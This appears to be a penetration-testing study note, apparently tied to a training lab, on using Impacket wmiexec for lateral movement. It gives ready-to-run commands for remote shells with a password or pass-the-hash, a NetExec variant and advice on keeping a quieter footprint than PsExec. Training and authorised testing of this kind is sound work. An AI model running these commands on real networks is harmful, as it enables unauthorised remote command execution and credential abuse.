# 04 — WMIexec
> 🏛️ [[🏛️ HOME]]  ·  [[🗂️ LATERAL_HUB]]

> [!TLDR]
> **WHEN:** You hold local-admin creds/hash and want a quieter remote shell than PsExec (no service created).
>
> **FLOW:** CONFIRM ADMIN → WMIEXEC → SEMI-INTERACTIVE SHELL
>
> **PRIMARY CHECKS:** admin on target · ports 135 + 445 reachable
>
> **GOAL:** Execute commands over WMI with a smaller footprint than a service-based exec.

## WHEN
Local-admin on the target; RPC (135) and SMB (445) reachable. Confirm admin with `nxc smb 172.16.5.25 -u .. -p ..` → `(Pwn3d!)`.

## CHECK
WMIexec spawns commands via **WMI (Win32_Process)** and returns output over an SMB share — **no service installed**, so it's quieter than PsExec but still logged at the WMI/process level.

## COMMAND
```bash
# Password auth
impacket-wmiexec inlanefreight.local/forend:Klmcargo2@172.16.5.25

# Pass-the-Hash
impacket-wmiexec inlanefreight.local/forend@172.16.5.25 -hashes :2b576acbe6bcfda7294d6bd18041b8fe
```

## OUTPUT
A semi-interactive shell (each command is a fresh process) running as the supplied user — admin context on the target.

## NEXT
- Loot creds → [[🪟 06_Windows_Credentials]]
- Need full SYSTEM/interactive → fall back to [[🐧 05_PsExec]]

## ALTERNATIVE
> [!TIP]
> Other quiet execs: `impacket-atexec` (Task Scheduler), `impacket-dcomexec` (DCOM). NetExec one-liner: `nxc smb 172.16.5.25 -u forend -H 2b576acbe6bcfda7294d6bd18041b8fe -x "whoami" --exec-method wmiexec`.

---
> [!INFO] 🗂️ Navigation
> Section hub → [[🗂️ LATERAL_HUB]]  ·  Manual home → [[README]]

